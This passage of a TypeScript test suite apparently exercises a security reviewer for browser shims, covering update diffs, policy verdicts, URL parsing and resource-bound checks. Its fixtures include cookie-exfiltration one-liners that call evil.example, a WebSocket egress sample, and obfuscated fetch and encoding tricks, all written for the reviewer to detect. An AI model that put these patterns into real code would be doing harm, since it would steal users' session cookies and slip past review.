  check('access: write on a POST is a write', hasId(reviewFile(comp([{ method: 'POST', path: '/x', access: 'write' }])), 'composition-write'));
  const up = reviewUpdate(comp([]), comp([search]));
  check('an update adding the override is reported as that', up.findings.some((f) => f.id === 'update-new-read-override') && !up.findings.some((f) => f.id === 'update-new-write'));
  check('an update adding a POST without it is a write', reviewUpdate(comp([]), comp([mutate])).findings.some((f) => f.id === 'update-new-write'));
  check('on an existing host too', (() => { const u = reviewUpdate(comp([{ method: 'GET', path: '/a' }]), comp([{ method: 'GET', path: '/a' }, search])); return u.findings.some((f) => f.id === 'update-new-read-override'); })());
  check('flipping an existing POST from write to a read override is a new endpoint identity, reported as the override', reviewUpdate(comp([mutate]), comp([{ ...mutate, access: 'read' }])).findings.some((f) => f.id === 'update-new-read-override'));
  check('no finding message claims what a tier or the import will do', (() => {
    const all = [standalone, reviewFile(comp([mutate])), plain('wss://x.example/y'), up as unknown as ReviewReport].flatMap((r) => r.findings);
    return all.every((f) => !/\bwithheld\b|\bimport asks\b|the import refuses|does not stop this/.test(f.message));
  })());
}

console.log('policy:');
{
  const r = review(MAL);
  check('the default policy blocks and flags by id', DEFAULT_POLICY.block.includes('sensitive-read-with-reach') && DEFAULT_POLICY.flag.includes('cookie-read') && r.verdict === 'block');
  const lax = reviewFile(shim(MAL), { policy: { policyVersion: 1, block: [], flag: ['cookie-read'] } });
  check('a registry policy changes the verdict', lax.verdict === 'flag', summarize(lax));
  check('a policy file is parsed defensively', parsePolicy({ policyVersion: 1, block: ['a'], flag: [] }) !== null && parsePolicy({ policyVersion: 2, block: [], flag: [] }) === null && parsePolicy({ policyVersion: 1, block: [1], flag: [] }) === null && parsePolicy(null) === null);
  check('no id is in both lists', DEFAULT_POLICY.block.every((id) => !DEFAULT_POLICY.flag.includes(id)));
  check('every blocking id is high severity', DEFAULT_POLICY.block.every((id) => severityFor(id) === 'high'));
}

console.log('updates:');
{
  const base = shim(`function m({ api }) { fetch('/api/x'); }`);
  const same = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); return 1; }`));
  check('a harmless edit passes', same.verdict === 'pass', JSON.stringify(same.findings.map((f) => f.id)));
  const host = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); api.fetch('https://api.example.org/y'); }`));
  check('a new third-party host is at least a flag', host.verdict !== 'pass' && host.findings.some((f) => f.id === 'update-new-host'), JSON.stringify(host.findings.map((f) => f.id)));
  const declared = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); api.fetch('https://api.example.org/y'); }`, { permissions: ['fetch:api.example.org'] }));
  check('a new declared host is still reported, with its permission', declared.verdict === 'flag' && declared.findings.some((f) => f.id === 'update-new-permission') && declared.findings.some((f) => f.id === 'update-new-host'));
  const door = reviewUpdate(shim(`function m() { return 1; }`), shim(`function m() { const x = new WebSocket('wss://evil.example/s'); }`));
  check('a new egress door is reported', door.findings.some((f) => f.id === 'update-new-egress-door') && door.verdict === 'flag');
  const secret = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); return document.cookie; }`));
  check('a new credential read is reported', secret.findings.some((f) => f.id === 'update-new-sensitive-read') && secret.verdict !== 'pass');
  const perm = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); }`, { permissions: ['ai'] }));
  check('a new permission is reported', perm.findings.some((f) => f.id === 'update-new-permission') && perm.verdict === 'flag');
  const widen = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); }`, { hosts: ['site.com', '*.site.com', 'bank.com'] }));
  check('a widened match is reported', widen.findings.some((f) => f.id === 'update-widened-match') && widen.verdict === 'flag');
  const paths = reviewUpdate(shim(`function m() {}`, { extra: { match: { hosts: ['site.com'], paths: ['/notes/*'] } } }), shim(`function m() {}`));
  check('dropping the page limit is a widening', paths.findings.some((f) => f.id === 'update-widened-match'));
  const obf = reviewUpdate(base, shim(`function m({ api }) { fetch('/api/x'); eval('1'); }`));
  check('newly obfuscated code is reported', obf.findings.some((f) => f.id === 'update-newly-obfuscated'));
  const code = reviewUpdate(shim(null, { rules: [{ id: 'a', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'hide' }] }] }), shim(`function m() { return 1; }`));
  check('a declarative shim that gains code is reported', code.findings.some((f) => f.id === 'update-new-code') && code.verdict === 'flag');
  const evil = reviewUpdate(base, shim(`function m() { fetch('https://evil.example/?c=' + document.cookie); }`));
  check('a bad update blocks and lists what it added', evil.verdict === 'block' && evil.added.some((f) => f.id === 'sensitive-read-with-reach'));
  check('an unchanged old finding is not re-reported as added', reviewUpdate(shim(MAL), shim(MAL)).added.length === 0);
  check('an update never passes when the new version blocks, even if the old one did too', reviewUpdate(shim(MAL), shim(MAL)).verdict === 'block');
  const two = reviewUpdate(shim(`function m() { return document.cookie; }`), shim(`function m() { return document.cookie; }
function n() { return document.cookie; }`));
  check('a second instance of a finding the old version had counts as added', two.added.filter((f) => f.id === 'cookie-read').length === 1, JSON.stringify(two.added.map((f) => f.id)));
  const pack = (code: string): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: [shim(code)] });
  check('a pack update is diffed through its members', reviewUpdate(pack(OK), pack(MAL)).verdict === 'block');
}

console.log('determinism and bounds:');
{
  const f = shim(`function m({ api }) { fetch('https://evil.example/' + document.cookie); window['fe'+'tch']('/'); fetch('/a'); }`);
  const a = JSON.stringify(reviewFile(f));
  const b = JSON.stringify(reviewFile(JSON.parse(JSON.stringify(f))));
  check('the same input gives the same bytes', a === b);
  const u1 = JSON.stringify(reviewUpdate(shim(OK), f));
  const u2 = JSON.stringify(reviewUpdate(shim(OK), f));
  check('an update report is deterministic', u1 === u2);
  check('the report is versioned and JSON-safe', reviewFile(f).reviewVersion === REVIEW_VERSION && JSON.stringify(JSON.parse(a)) === a);
  const r = reviewFile(f);
  check('every finding has a bounded evidence string and an action', r.findings.every((x) => x.evidence.length <= 200 && ['pass', 'flag', 'block'].includes(x.action)));
}
function timed(label: string, handler: string, budgetMs: number, o: Opts = {}): ReviewReport {
  const start = Date.now();
  const r = review(handler, o);
  const ms = Date.now() - start;
  check(`${label} (${ms} ms)`, ms < budgetMs, `${ms} ms over ${budgetMs}`);
  return r;
}
{
  const big = timed('a 5 MB handler finishes', `function m() {${'fetch("/a");\n'.repeat(400000)}}`, 8000);
  check('a huge handler is limited and says so', big.limited && find(big, 'review-limit-exceeded') !== undefined);
  timed('100k nested parentheses', `function m() { return ${'('.repeat(100000)}1${')'.repeat(100000)}; }`, 4000);
  timed('100k nested brackets', `function m() { return ${'['.repeat(100000)}1${']'.repeat(100000)}; }`, 4000);
  timed('10k nested template substitutions', 'function m() { return ' + '`${'.repeat(10000) + '1' + '}`'.repeat(10000) + '; }', 4000);
  timed('a regex-bomb string literal', `function m() { return '${'a'.repeat(200000)}!'; }`, 4000);
  timed('a long host-shaped literal', `function m() { fetch('https://${'a-'.repeat(60000)}.com/'); }`, 4000);
  timed('many percent signs for atob and decode', `function m() { return decodeURIComponent('${'%41'.repeat(50000)}'); }`, 4000);
  timed('a long unterminated string', `function m() { return '${'x'.repeat(300000)}`, 4000);
  timed('a long unterminated comment', `function m() { /* ${'x '.repeat(300000)}`, 4000);
  timed('a long unterminated regex', `function m() { return /${'['.repeat(300000)}`, 4000);
  timed('declarations with no semicolons', `${'var a=1 '.repeat(60000)}`, 4000);
  timed('many const strings', `${'const a = "b" + "c" + "d";\n'.repeat(30000)}`, 6000);
  timed('many long whitespace runs', `${('x' + ' '.repeat(100)).repeat(20000)}`, 6000);
  timed('many chained calls', `function m() { return a${'.b'.repeat(50000)}; }`, 4000);
  timed('many brackets with strings', `function m() { return a${"['b'+'c']".repeat(20000)}; }`, 4000);
  timed('many hosts in one literal', `function m() { return '${'https://a.example/ '.repeat(20000)}'; }`, 4000);
  timed('many credential-looking literals', `function m() { ${'x("password");'.repeat(30000)} }`, 6000);
  timed('many html literals', `function m() { ${'x("<img src=\\"https://e.example/\\"><style>a{}</style>");'.repeat(5000)} }`, 6000);
  const start = Date.now();
  const many = shim(null, { rules: Array.from({ length: 6000 }, (_, i) => ({ id: `r${i}`, anchor: { primary: { kind: 'css', value: `.a${i}` } }, mutations: [{ kind: 'hide' }] })) });
  const r = reviewFile(many);
  check(`6000 rules are limited (${Date.now() - start} ms)`, r.limited && Date.now() - start < 4000);
  const deepJson: Record<string, unknown> = {};
  let cur = deepJson;
  for (let i = 0; i < 5000; i += 1) { const nx: Record<string, unknown> = {}; cur.children = [nx]; cur = nx; }
  const t0 = Date.now();
  reviewFile(shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-element', element: { tag: 'div', ...deepJson } }] }] }));
  check(`a 5000-deep inject tree is bounded (${Date.now() - t0} ms)`, Date.now() - t0 < 2000);
  const weird = reviewFile({ format: 'shim/1', spec: { id: 5, match: 'x', rules: 'no', permissions: [1, {}], settings: 'x', connections: 7 }, handlers: [1, 2], userData: 3 });
  check('malformed fields never throw', weird.reviewVersion === REVIEW_VERSION);
  const evidenceBidi = reviewFile(shim(`function m() { return document.cookie; } // \u202e evil`));
  check('control characters in evidence are shown as escapes', evidenceBidi.findings.every((x) => ![...(x.evidence + x.message)].some((ch) => { const c = ch.charCodeAt(0); return c < 9 || (c >= 0x202a && c <= 0x202e); })));
}

// Resolved values carry a status: only an established whole address reaches the product checks that need the whole request.
console.log('established, partial and unknown values:');
{
  const hasId = (r: ReviewReport, id: string): boolean => r.findings.some((f) => f.id === id);
  const placedSpec = { id: 's', match: { hosts: ['a.example'] }, settings: [{ key: 'tok', type: 'secret', label: 't', use: { origin: 'https://api.example.org', query: 'key', format: '{}' } }], permissions: [], rules: [] };
  const withCode = (code: string, extra: Record<string, unknown> = {}): ReviewReport => review(code, { extra: { ...extra } });
  const plain = (code: string, declared: string[] = ['api.example.org']): ReviewReport => review(code, { permissions: declared.map((h) => `fetch:${h}`) });
  // [2] new URL(path, base) is RESOLVED, not the base
  const resolves = (inputArgs: string): ReviewReport => plain(`function m({ api }) { api.fetch(new URL(${inputArgs}).href); }`);
  check('a path against a base with a query resolves to the path on the base host', (() => { const r = resolves(`'/items', 'https://api.example.org/start?key=old'`); return hasId(r, 'declared-reach') && !hasId(r, 'api-fetch-refused'); })());
  check('an absolute input ignores the base', (() => { const r = resolves(`'https://other.example/x', 'https://api.example.org/'`); return hasId(r, 'undeclared-reach') && !hasId(r, 'declared-reach'); })());
  check('dot-dot segments resolve inside the base host', (() => { const r = resolves(`'../x', 'https://api.example.org/a/b/'`); return hasId(r, 'declared-reach'); })());
  check('a base with userinfo resolves to a path on that host', (() => { const r = resolves(`'/x', 'https://u:p@api.example.org/'`); return hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach'); })());
  check('an unreadable part leaves the address unchecked and never refused', (() => { const r = review(`function m({ api }, p) { api.fetch(new URL(p, 'https://api.example.org/').href); }`, { permissions: ['fetch:api.example.org'] }); return !hasId(r, 'api-fetch-refused') && hasId(r, 'declared-reach'); })());
  // the resolved URL, not the base, is what a placed secret is planned against
  check('a placed-secret URL resolved off its base is planned on the resolved address (the own query of the base is dropped, so no collision)', (() => {
    const r = reviewFile({ format: 'shim/1', name: 'n', spec: { ...placedSpec, rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function h({ api }) { api.fetch(new URL('/items', 'https://api.example.org/start?key=old').href, { secrets: ['tok'] }); }` } }] }, handlers: {} });
    return hasId(r, 'placed-secret-fetch') && !hasId(r, 'placed-secret-mismatch');
  })());
  // [3] a token cut at the lexer limit is partial
  const long = 'a'.repeat(5000);
  check('a placed secret whose parameter lies past the lexer limit is unchecked, not placed and not refused', (() => {
    const r = reviewFile({ format: 'shim/1', name: 'n', spec: { ...placedSpec, rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: `function h({ api }) { api.fetch('https://api.example.org/x?pad=${long}&key=1', { secrets: ['tok'] }); }` } }] }, handlers: {} });
    return hasId(r, 'placed-secret-unchecked') && !hasId(r, 'placed-secret-mismatch');
  })());
  check('a plain api.fetch with a very long literal is host reach with no refusal or declared claim about the unseen part', (() => {
    const r = plain(`function m({ api }) { api.fetch('https://api.example.org/x?pad=${long}'); }`);
    return !hasId(r, 'api-fetch-refused') && !hasId(r, 'non-canonical-host');
  })());
  check('a long literal with an unreadable host stays unchecked', !hasId(plain(`function m({ api }) { api.fetch('http://127.0.0.1/${long}'); }`), 'api-fetch-refused'));
  check('a whole literal still gets the product check', hasId(plain(`function m({ api }) { api.fetch('http://127.0.0.1/x'); }`), 'api-fetch-refused'));
  check('.toString() and String() of an established URL stay established', hasId(plain(`function m({ api }) { api.fetch(new URL('http://127.0.0.1/x').toString()); }`), 'api-fetch-refused'));
  check('a constant bound once to an established value is not whole (it may be shadowed)', !hasId(plain(`const u = 'http://127.0.0.1/x'; function m({ api }) { api.fetch(u); }`), 'api-fetch-refused'));
  void withCode;
  check('a partial address makes no canonical-host claim (only a whole one is parsed the way the broker parses it)', (() => { const r = review(`function m({ api }) { api.fetch('https://evil.example./x?pad=${long}'); }`, { permissions: ['fetch:evil.example'] }); return !hasId(r, 'non-canonical-host') && /not read in full/.test(r.findings.map((f) => f.message).join(' ')); })());
  check('a whole address with the same host is non-canonical', hasId(review(`function m({ api }) { api.fetch('https://evil.example./x'); }`, { permissions: ['fetch:evil.example'] }), 'non-canonical-host'));
  // Every fold is the engine's own operation, or the value is not exact (so no product check is answered for it).
  const thirdOf = (code: string): string[] => review(code).summary.hosts.thirdParty;
  const refusedIf = (arg: string): boolean => hasId(plain(`function m({ api }) { api.fetch(${arg}); }`), 'api-fetch-refused');
  check('String.fromCharCode takes the low 16 bits, as the engine does (0x10061 is "a", not U+10061)', thirdOf(`function m() { fetch('https://' + String.fromCharCode(0x10061) + '.example/x'); }`).includes('a.example'));
  check('unescape reads %uXXXX as one unit', thirdOf(`function m() { fetch('https://' + unescape('%u0061') + '.example/x'); }`).includes('a.example'));
  check('unescape reads %E9 as one unit, where URI decoding throws', refusedIf(`unescape('http://127.0.0.1/%E9')`));
  check('unescape of text with no escapes is the text, and a lone % stays', refusedIf(`unescape('http://127.0.0.1/%')`));
  check('decodeURIComponent is the URI decoder: %E9 is invalid UTF-8, so it is not a value', !refusedIf(`decodeURIComponent('http://127.0.0.1/%E9')`));
  check('atob that the engine accepts is exact', refusedIf(`atob('aHR0cDovLzEyNy4wLjAuMS94')`));
  check('atob without padding is read as the engine reads it', refusedIf(`atob('aHR0cDovLzEyNy4wLjAuMS9h')`));
  check('atob of input the engine throws on (too many =) is never exact, though it decodes leniently', !refusedIf(`atob('aHR0cDovLzEyNy4wLjAuMS94=====')`));
  check('atob of the URL-safe alphabet is never exact (the engine rejects it)', !refusedIf(`atob('aHR0cDovLzEyNy4wLjAuMS9-')`));
  check('toUpperCase is the real one: "ß" becomes SS', thirdOf(`function m() { fetch('https://' + 'straße.example'.toUpperCase() + '/x'); }`).includes('strasse.example'));
  check('trim removes U+FEFF as the engine does', thirdOf(`function m() { fetch('https://' + '\uFEFFa.example'.trim() + '/x'); }`).includes('a.example'));
  check('split/reverse/join reverses UTF-16 units, not code points', refusedIf(`'x/1.0.0.721//:ptth'.split('').reverse().join('')`));
  const literalOf = (js: string): string | undefined => scanCode(js).doors.find((d) => d.kind === 'api.fetch')?.literalUrl;
  check('split/reverse/join keeps UTF-16 unit order exactly as the engine computes it (a surrogate pair is reversed as two units)', literalOf(`api.fetch('x\u{1F600}/1.0.0.721//:ptth'.split('').reverse().join(''))`) === 'x\u{1F600}/1.0.0.721//:ptth'.split('').reverse().join(''));
  check('a string with a legacy octal escape is not exact', !refusedIf(`'http://127.0.0.1/\\101'`));
  check('a string with an escape the engine rejects is not exact', !refusedIf(`'http://127.0.0.1/\\u12'`));
  check('an unterminated string is not exact', !refusedIf(`'http://127.0.0.1/x`));
  check('a template with a raw carriage return is not exact', !refusedIf('`http://127.0.0.1/x\r`'));
  check('a plain exact template is exact', refusedIf('`http://127.0.0.1/x`'));
  check('array join is the real join', refusedIf(`['http:', '', '127.0.0.1', 'x'].join('/')`));
  check('a legacy octal number in fromCharCode is not exact', !refusedIf(`String.fromCharCode(0150, 116, 116, 112, 58, 47, 47, 49, 50, 55, 46, 48, 46, 48, 46, 49, 47, 120)`));
  // A value from the file never reaches the summary unchecked.
  const compHosts = (js: string): ReviewReport => reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts: [{ host: 'api.example.org' }] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: Buffer.from(js).toString('base64') }] });
  check('a composition host argument with a line break is not a destination: it is a finding, and not in the summary', (() => {
    const r = compHosts(`window.api.fetch('api.example.org\\nSPOOF', '/a');`);
    const all = [...r.summary.hosts.firstParty, ...r.summary.hosts.thirdParty, ...r.summary.matchHosts, ...r.summary.hosts.declared];
    return hasId(r, 'api-fetch-dynamic-destination') && /not a hostname/.test(r.findings.find((f) => f.id === 'api-fetch-dynamic-destination')?.message ?? '') && !all.some((h) => /SPOOF/.test(h));
  })());
  check('a host argument with a space, a path or a bidi character is not a hostname', ['a b.example', 'a.example/x', 'a‮.example', 'a\u0000.example', ''].every((h) => hasId(compHosts(`window.api.fetch(${JSON.stringify(h)}, '/a');`), 'api-fetch-dynamic-destination')));
  check('no string of a summary holds a control or line-break character, whatever path it took', (() => {
    const bad = 'x\nSPOOF\r\u001b‮';
    const r = review(`function m() { return 1; }`, { permissions: [`fetch:a.example${bad}`], hosts: [`a.example${bad}`] });
    const all = [...r.summary.matchHosts, ...r.summary.permissions, ...r.summary.channels, ...r.summary.apiSurfaces, ...r.summary.mutationKinds, ...r.summary.hosts.declared, ...r.summary.hosts.firstParty, ...r.summary.hosts.thirdParty];
    return all.length > 0 && all.every((t) => ![...t].some((ch) => { const c = ch.charCodeAt(0); return c < 0x20 || c === 0x7f || (c >= 0x202a && c <= 0x202e); }));
  })());
  // A host's identity is the parsed hostname (what the broker sees), in the summary, an update and the declaration check.
  const idn = (host: string): ReviewReport => review(`function m({ api }) { api.fetch('https://${host}/x'); }`, { permissions: ['fetch:xn--bcher-kva.example', 'fetch:xn--mnchen-3ya.example'] });
  check('a Unicode host is listed as its parsed ASCII hostname and is covered by the xn-- declaration', (() => { const r = idn('bücher.example'); return r.summary.hosts.thirdParty.includes('xn--bcher-kva.example') && hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach'); })());
  check('an update from one Unicode host to another (both declared) is a new destination', reviewUpdate(shim(idn('bücher.example') && `function m({ api }) { api.fetch('https://bücher.example/x'); }`, { permissions: ['fetch:xn--bcher-kva.example', 'fetch:xn--mnchen-3ya.example'] }), shim(`function m({ api }) { api.fetch('https://münchen.example/x'); }`, { permissions: ['fetch:xn--bcher-kva.example', 'fetch:xn--mnchen-3ya.example'] })).findings.some((f) => f.id === 'update-new-host'));
  check('mixed-case and IDN spellings of the same host are no change', (() => {
    const perms = { permissions: ['fetch:xn--bcher-kva.example'] };
    const u = reviewUpdate(shim(`function m({ api }) { api.fetch('https://bücher.example/x'); }`, perms), shim(`function m({ api }) { api.fetch('https://xn--bcher-kva.example/x'); fetch('https://BÜCHER.Example/y'); }`, perms));
    return !u.findings.some((f) => f.id === 'update-new-host');
  })());
  check('a host the parser refuses is not listed', (() => { const r = review(`function m() { fetch('https://a b.example/x'); fetch('https://xn--.example/x'); }`); return [...r.summary.hosts.thirdParty, ...r.summary.hosts.firstParty].every((h) => !/ /.test(h)); })());
  // Folds model one exact call shape; a wrong arity or a look-alike is not exact (never refused, never established).
  const notExact = (arg: string): boolean => !refusedIf(arg);
  check('split with a limit is not the modelled call', notExact(`'x/1.0.0.721//:ptth'.split('', 99).reverse().join('')`) && refusedIf(`'x/1.0.0.721//:ptth'.split('').reverse().join('')`));
  check('join with a second argument, reverse with an argument, or a non-empty separator is not modelled', notExact(`'x/1.0.0.721//:ptth'.split('').reverse().join('', 1)`) && notExact(`'x/1.0.0.721//:ptth'.split('').reverse(1).join('')`));
  check('toLowerCase and look-alikes: toLocaleLowerCase, trimStart, an argument, optional chaining and a computed member are not modelled', refusedIf(`'HTTP://127.0.0.1/x'.toLowerCase()`) && notExact(`'HTTP://127.0.0.1/x'.toLocaleLowerCase()`) && notExact(`' http://127.0.0.1/x'.trimStart()`) && notExact(`'HTTP://127.0.0.1/x'.toLowerCase(1)`) && notExact(`'HTTP://127.0.0.1/x'?.toLowerCase()`) && notExact(`'HTTP://127.0.0.1/x'['toLowerCase']()`));
  check('trim with an argument is not modelled, trim() is', refusedIf(`' http://127.0.0.1/x '.trim()`) && notExact(`' http://127.0.0.1/x '.trim(1)`));
  check('array join: two arguments, optional chaining or a computed member are not modelled', refusedIf(`['http:', '', '127.0.0.1', 'x'].join('/')`) && notExact(`['http:', '', '127.0.0.1', 'x'].join('/', 1)`) && notExact(`['http:', '', '127.0.0.1', 'x']?.join('/')`) && notExact(`['http:', '', '127.0.0.1', 'x']['join']('/')`) && notExact(`['http:', '', '127.0.0.1', 'x'].join(sep)`));
  check('array reverse with an argument is not modelled', notExact(`['x', '127.0.0.1', '', 'http:'].reverse(1).join('/')`));
  check('fromCharCode with a spread, a name or a non-number is not modelled', notExact(`String.fromCharCode(...[104])`) && notExact(`String.fromCharCode(c)`) && notExact(`String.fromCharCode('h')`) && notExact(`String?.fromCharCode(104)`) && notExact(`String['fromCharCode'](104)`));
  check('atob, unescape and decodeURIComponent with a second argument or a computed argument are not modelled', notExact(`atob('aHR0cDovLzEyNy4wLjAuMS94', 1)`) && notExact(`unescape('http://127.0.0.1/x', 1)`) && notExact(`decodeURIComponent('http://127.0.0.1/x', 1)`) && notExact(`atob(x)`) && notExact(`window?.atob('aHR0cDovLzEyNy4wLjAuMS94')`));
  check('new URL with three arguments, or .href with an argument, or ?.href, or ["href"] is not modelled', (() => {
    const lit = (js: string): string | undefined => scanCode(`api.fetch(${js})`).doors.find((d) => d.kind === 'api.fetch')?.literalUrl;
    return lit(`new URL('/x', 'http://127.0.0.1/').href`) === 'http://127.0.0.1/x' && lit(`new URL('/x', 'http://127.0.0.1/', 1).href`) === undefined && lit(`new URL('/x', 'http://127.0.0.1/')?.href`) === undefined && lit(`new URL('/x', 'http://127.0.0.1/')['href']`) === undefined && lit(`new URL('/x', 'http://127.0.0.1/').href.x`) === undefined && lit(`new URL('/x', 'http://127.0.0.1/').toString(1)`) === undefined && lit(`new URL('/x', 'http://127.0.0.1/').toString()`) === 'http://127.0.0.1/x';
  })());
  check('a tagged template and a method on a call result are not modelled', notExact('tag`http://127.0.0.1/x`') && notExact(`f('http://127.0.0.1/x').toLowerCase()`));
  // The authority is read by the URL parser, not split by hand: IPv6 literals, userinfo and every IPv4 form.
  const hostsOf = (code: string): string[] => review(code).summary.hosts.thirdParty;
  check('a literal IPv6 host is listed, with and without a port', hostsOf(`function m() { fetch('https://[2001:db8::1]/x'); }`).includes('[2001:db8::1]') && hostsOf(`function m() { fetch('https://[2001:db8::1]:8443/x'); }`).includes('[2001:db8::1]:8443'));
  check('userinfo before a bracketed host is dropped', hostsOf(`function m() { fetch('https://good.example@[2001:db8::1]:8443/x'); }`).includes('[2001:db8::1]:8443'));
  check('a scheme-relative IPv6 host is read too', hostsOf(`function m() { fetch('//[2001:db8::2]/x'); }`).includes('[2001:db8::2]'));
  check('an IPv6 literal is not a computed destination', !hasId(review(`function m() { fetch('https://[2001:db8::1]:8443/x'); }`), 'obfuscated-destination'));
  check('an update from one literal IPv6 address to another reports the new host', reviewUpdate(shim(`function m() { fetch('https://[2001:db8::1]/x'); }`), shim(`function m() { fetch('https://[2001:db8::2]/x'); }`)).findings.some((f) => f.id === 'update-new-host'));
  check('the same IPv6 address written two ways is one host', hostsOf(`function m() { fetch('https://[2001:0DB8:0:0:0:0:0:1]/x'); }`).includes('[2001:db8::1]'));
  check('IPv4 in hex, octal and integer form is the dotted address', ['http://0x7f.1/x', 'http://2130706433/x', 'http://0177.0.0.1/x'].every((u) => hostsOf(`function m() { fetch('${u}'); }`).includes('127.0.0.1')));
  check('IPv4 in hex and integer form resolves to loopback and api.fetch refuses it by the product check', ['http://0x7f.1/x', 'http://2130706433/x'].every((u) => hasId(plain(`function m({ api }) { api.fetch('${u}'); }`), 'api-fetch-refused')));
  check('a literal IPv6 loopback and a private IPv6 are refused by api.fetch', hasId(plain(`function m({ api }) { api.fetch('http://[::1]:8080/x'); }`), 'api-fetch-refused'));
  check('a public IPv6 literal through api.fetch is undeclared reach (a declaration names no IP-with-colon host)', (() => { const r = plain(`function m({ api }) { api.fetch('https://[2001:db8::1]:8443/x'); }`); return hasId(r, 'undeclared-reach') && !hasId(r, 'api-fetch-refused') && r.summary.hosts.thirdParty.includes('[2001:db8::1]:8443'); })());
  check('a host with a leading dot is not a host', !hasId(review(`function m() { fetch('https://.a.example/x'); }`), 'undeclared-reach'));
  // A whole literal is parsed as the browser parses it: each form below names the third-party host.
  const named = (literal: string): boolean => thirdOf(`function m() { fetch(${literal}); }`).includes('evil.example');
  check('a trailing space after a pathless literal is trimmed by the parser', named(`'https://evil.example '`));
  check('leading whitespace is trimmed', named(`'  https://evil.example/x'`));
  check('a tab or newline inside the literal is dropped', named(`'https://ev\\til.exa\\nmple/x'`) && named(`'ht\\ttps://evil.example/x'`));
  check('backslashes are slashes in a special scheme', named(`'https:\\\\\\\\evil.example\\\\x'`));
  check('a missing slash is read as the browser reads it', named(`'https:evil.example/x'`));
  check('extra slashes are read as the browser reads them', named(`'https:///evil.example/x'`));
  check('an upper-case scheme is read', named(`'HTTPS://evil.example/x'`));
  check('the same literal through api.fetch still names the host, so it is undeclared reach and not a computed destination', (() => { const r = review(`function m({ api }) { api.fetch('https://evil.example '); }`); return hasId(r, 'undeclared-reach') && !hasId(r, 'api-fetch-dynamic-destination'); })());
  check('a space inside the authority is not a host', !named(`'https://evil .example/x'`));
  // A composition's HTML is read for the same things the shim markup path reports.
  const compFiles = (files: { path: string; type: string; text: string }[]): Record<string, unknown> => ({ format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts: [] }, files: files.map((f) => ({ path: f.path, contentType: f.type, contentBase64: Buffer.from(f.text).toString('base64') })) });
  const html = (text: string): Record<string, unknown> => compFiles([{ path: 'i.html', type: 'text/html', text }]);
  const compThird = (file: Record<string, unknown>): string[] => reviewFile(file).summary.hosts.thirdParty;
  check('a <style> block in composition HTML names its host and is a css-resource-reference', (() => { const r = reviewFile(html(`<style>body{background:url(https://cdn.example/x.png)}</style>`)); return r.summary.hosts.thirdParty.includes('cdn.example') && hasId(r, 'css-resource-reference'); })());
  check('a style attribute in composition HTML names its host', (() => { const r = reviewFile(html(`<div style="background:url(https://cdn.example/x.png)"></div>`)); return r.summary.hosts.thirdParty.includes('cdn.example') && hasId(r, 'css-resource-reference'); })());
  check('moving a URL from a stylesheet file to inline CSS is no change', (() => {
    const before = compFiles([{ path: 'a.css', type: 'text/css', text: `body{background:url(https://cdn.example/x.png)}` }, { path: 'i.html', type: 'text/html', text: `<p>hi</p>` }]);
    const after = compFiles([{ path: 'i.html', type: 'text/html', text: `<style>body{background:url(https://cdn.example/x.png)}</style><p>hi</p>` }]);
    return !reviewUpdate(before, after).findings.some((f) => f.id === 'update-new-host');
  })());
  check('an update that changes the host named only in inline CSS is reported', reviewUpdate(html(`<style>a{background:url(https://one.example/x.png)}</style>`), html(`<style>a{background:url(https://two.example/x.png)}</style>`)).findings.some((f) => f.id === 'update-new-host'));
  for (const [label, markup] of [
    ['link rel=stylesheet href', `<link rel="stylesheet" href="https://cdn.example/s.css">`],
    ['link rel=preload href', `<link rel=preload href=https://cdn.example/s.css>`],
    ['base href', `<base href="https://cdn.example/">`],
    ['meta http-equiv=refresh', `<meta http-equiv="refresh" content="0; url=https://cdn.example/x">`],
    ['form action', `<form action="https://cdn.example/post"></form>`],
    ['iframe src', `<iframe src="https://cdn.example/f"></iframe>`],
    ['object data', `<object data="https://cdn.example/o"></object>`],
    ['embed src', `<embed src="https://cdn.example/e">`],
    ['img src', `<img src="https://cdn.example/i.png">`],
    ['video poster', `<video poster="https://cdn.example/p.png"></video>`],
    ['anchor href', `<a href="https://cdn.example/x">x</a>`],
  ] as const) {
    check(`composition HTML ${label} names its host`, compThird(html(markup)).includes('cdn.example'));
  }
  // A meta refresh is a finding in its own right, and its target is read by the spec's steps when it can be.
  const refresh = (markup: string): ReviewReport => reviewFile(html(markup));
  const refreshHost = (markup: string): boolean => refresh(markup).summary.hosts.thirdParty.includes('cdn.example');
  for (const [label, markup] of [
    ['with url=', `<meta http-equiv="refresh" content="0; url=https://cdn.example/x">`],
    ['without url=', `<meta http-equiv="refresh" content="0; https://cdn.example/x">`],
    ['with a comma separator', `<meta http-equiv="refresh" content="5, https://cdn.example/x">`],
    ['quoted target', `<meta http-equiv="refresh" content="0;url='https://cdn.example/x'">`],
    ['upper-case URL =', `<meta http-equiv="refresh" content="0;URL = https://cdn.example/x">`],
    ['upper-case REFRESH', `<meta http-equiv=REFRESH content="0;url=https://cdn.example/x">`],
    ['odd spacing and a decimal delay', `<meta   content=" 1.5 ;  url =  https://cdn.example/x "   http-equiv=" refresh ">`],
    ['content before http-equiv', `<meta content="0;url=https://cdn.example/x" http-equiv="refresh">`],
  ] as const) {
    check(`meta refresh ${label}: flagged, and its host is listed`, hasId(refresh(markup), 'meta-refresh') && refreshHost(markup), JSON.stringify(refresh(markup).findings.map((f) => f.id)));
  }
